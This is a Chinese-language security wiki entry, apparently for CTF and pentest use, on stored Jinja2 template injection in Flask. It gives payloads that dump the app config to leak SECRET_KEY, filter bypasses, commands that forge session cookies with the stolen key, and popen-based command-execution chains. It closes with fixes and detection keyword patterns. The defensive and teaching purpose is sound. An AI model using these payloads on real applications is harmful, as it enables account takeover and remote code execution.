---
id: web-python-ssti-flask-config-items-secret-key
title: Flask 存储型 SSTI：用户输入进入模板后 {{ config.items() }} 回显全部配置并读出 SECRET_KEY
type: scenario
domain: web
path: web/python/ssti
technique: flask-ssti-config-items-secret-key
tags:
- web
- python
- flask
- jinja2
- ssti
- config
- secret-key
- information-disclosure
- stored-ssti
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1417
  verified_at: '2026-12-20T10:03:07+08:00'
  notes: 已对照原文与截图核对：机制、前提、步骤与 PoC 一致；无未验证点
url: /docs/web/python/ssti/web-python-ssti-flask-config-items-secret-key/
draft: false
kb_aliases:
- config.items() 泄露
- Flask SSTI 读 SECRET_KEY
- Jinja2 config 全局
- 存储型 SSTI
- '{{1+1}} 探测'
- Flask 配置对象回显
---

## 一句话结论

应用把用户可控的文本（如卡片/题目的 Question 与 Answer 字段）当 Jinja2 模板渲染（`render_template_string` 或拼接模板源）时形成存储型 SSTI：在输入里放 `{{1+1}}`，列表页回显 `2` 即可确认模板被求值；再提交 `{{ config.items() }}`，Jinja2 会调用 Flask 注入模板全局的 `config`（`Config` 字典）并输出全部键值，其中的 `SECRET_KEY` 直接泄露（有的题直接把 SECRET_KEY 当 flag）。

## 原理

- **SSTI 入口**：Flask 模板用 `{{ ... }}` 求值任意 Jinja2 表达式。如果服务端对用户输入执行 `render_template_string(user_input)`，或把用户字段拼进模板源码后再 `render_template`，用户输入里的表达式就会被当作代码执行。输入先入库、稍后列表/详情页再渲染时就是存储型 SSTI。
- **config 是模板默认全局**：Flask 在创建 Jinja2 环境时执行 `app.jinja_env.globals.update(config=app.config, request=..., session=..., g=..., url_for=..., get_flashed_messages=...)`，因此模板中无需 `__globals__`/`__class__` 链即可直接引用 `config`。
- **config.items() 的输出**：`app.config` 是 `flask.config.Config(dict)`，`.items()` 返回所有键值的可迭代对象。Jinja2 对 `{{ config.items() }}` 求值后把结果转字符串输出，典型内容包括 `SECRET_KEY`、`SESSION_COOKIE_NAME`、`SQLALCHEMY_DATABASE_URI`、`SQLALCHEMY_TRACK_MODIFICATIONS`、`DEBUG`、`TRAP_*` 等，`SECRET_KEY` 就在这个列表里。
- **为什么判为高危**：`SECRET_KEY` 是 Flask 客户端 session Cookie 的 HMAC 签名密钥。泄露后攻击者可用 `flask-unsign`/`flask-session-cookie-manager`/`itsdangerous` 离线签发任意 session 字段（如 `user_id=1`、`admin=True`），冒充管理员；config 还会暴露数据库连接串、第三方密钥等。
- **探测与结果一致**：`{{1+1}}` 在 Question 与 Answer 两处输入后，列表页两处都显示 `2` 而不是 `1`，说明两个字段都进入了模板求值（不是只做文本替换）。

## 触发条件

- Flask + Jinja2，用户输入被传给 `render_template_string` 或拼入模板字符串后被 `render_template` 渲染。
- 环境未使用沙箱（`SandboxedEnvironment`）或沙箱未限制 `config`、`__globals__`、`__class__` 等属性。
- 输入点未被过滤 `{{`、`}}`、`config` 等关键字（或过滤可绕过）。
- 应用中 `SECRET_KEY` 位于 `app.config`（Flask 默认如此）。

## 利用步骤

1. 找到会“原样回显/稍后渲染”用户文本的功能（注册资料、卡片、留言、模板片段、自定义页面等）。
2. 提交 `{{1+1}}`（或 `{{7*7}}`）并查看渲染结果；若显示 `2`/`49` 而不是原字符串，确认 SSTI。注意以存储型形式触发时要回到列表/详情页看。
3. 提交 `{{ config.items() }}`，在响应里搜索 `SECRET_KEY`；也可直接 `{{ config['SECRET_KEY'] }}` 或 `{{ config }}`。
4. 若 `()` 被拦：`{{ config|attr('items')() }}`；若 `config` 被拦：走 `{{ get_flashed_messages.__globals__['current_app'].config }}` 等链（见关联）。
5. 拿到 `SECRET_KEY` 后构造伪造 session：把目标用户 id/用户名/角色写入 JSON，用密钥签名（`flask-unsign --sign` 或 `session_cookie_manager.py encode -s <secret>`），替换浏览器 `session` Cookie 访问后台/受保护页面。
6. 若目标是命令执行而非取配置，可继续用 `{{ lipsum.__globals__['os'].popen('id').read() }}` 等链（见关联）。

## PoC

```text
Question: {{1+1}}
Answer:   {{1+1}}
→ 列表页显示 2 / 2，确认模板被求值

Question: {{ config.items() }}
→ dict_items([('DEBUG', False), ..., ('SECRET_KEY', '<secret>'), ('SESSION_COOKIE_NAME', 'session'), ...])

Question: {{ config['SECRET_KEY'] }}
→ <secret>
```

```bash
# 拿到 SECRET_KEY 后伪造 Flask session（示例）
python session_cookie_manager.py encode -s "<SECRET_KEY>" -t "{'user_id': 1}"
# 或
flask-unsign --sign --secret "<SECRET_KEY>" --cookie "{'user_id': 1}"
```

## 变体与关联

- **读取配置的等价写法**：`{{ config }}`、`{{ config.items() }}`、`{{ config['SECRET_KEY'] }}`、`{{ config.get('SECRET_KEY') }}`；被过滤时用 `|attr('items')()`、`['SEC'+'RET_KEY']`。
- **config 全局被移除时**：`{{ get_flashed_messages.__globals__['current_app'].config }}`（[[web-python-ssti-jinja2-current-app-config-recovery]]）。
- **从配置到 RCE**：`{{ lipsum.__globals__['os'].popen('id').read() }}`、`{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}`（[[web-python-ssti-jinja2-flask-globals-rce]]）；命令结果直接回显。
- **二次格式化入口**：用户字段进入 `.format()` 后经 `current_app.config` 泄露 SECRET_KEY（[[web-python-ssti-flask-double-format-sqlalchemy-model-globals-secret-key]]）。
- **密钥泄露后伪造 session**：[[web-python-framework-flask-session-weak-secret-bruteforce-forge-enum]]、[[ctf-web-flask-secret-key-session-cookie-forge-balance]]（用泄露的 SECRET_KEY 签任意用户字段）。
- **边界**：模板以变量方式渲染（`render_template('x.html', q=user_input)`，模板内 `{{ q }}`）时不会二次求值，SSTI 不成立；沙箱禁用 `config`/属性访问时需另找 gadgets。

## 检测与防御

- **修复**：不要把用户输入拼进模板源码或用 `render_template_string` 渲染用户数据；用 `render_template` + 变量插值，并保持 Jinja2 autoescape。
- **沙箱**：必须动态渲染时使用 `SandboxedEnvironment`，移除/限制 `config`、`__globals__`、`__class__`、`__subclasses__`、`__builtins__` 等；禁止用户输入进入模板源码。
- **密钥管理**：`SECRET_KEY` 用强随机值、从环境变量/KMS 注入，不硬编码、不放进模板可读的配置对象之外；泄露后立即轮换并使旧会话失效。
- **检测**：请求/入库内容出现 `{{`、`{%`、`config`、`__globals__`、`popen`、`lipsum`；渲染结果中出现 `dict_items`、`Config`、高熵密钥样式字符串；WAF 规则匹配 Jinja2 表达式语法；对用户内容做“模板语法字符”监测。
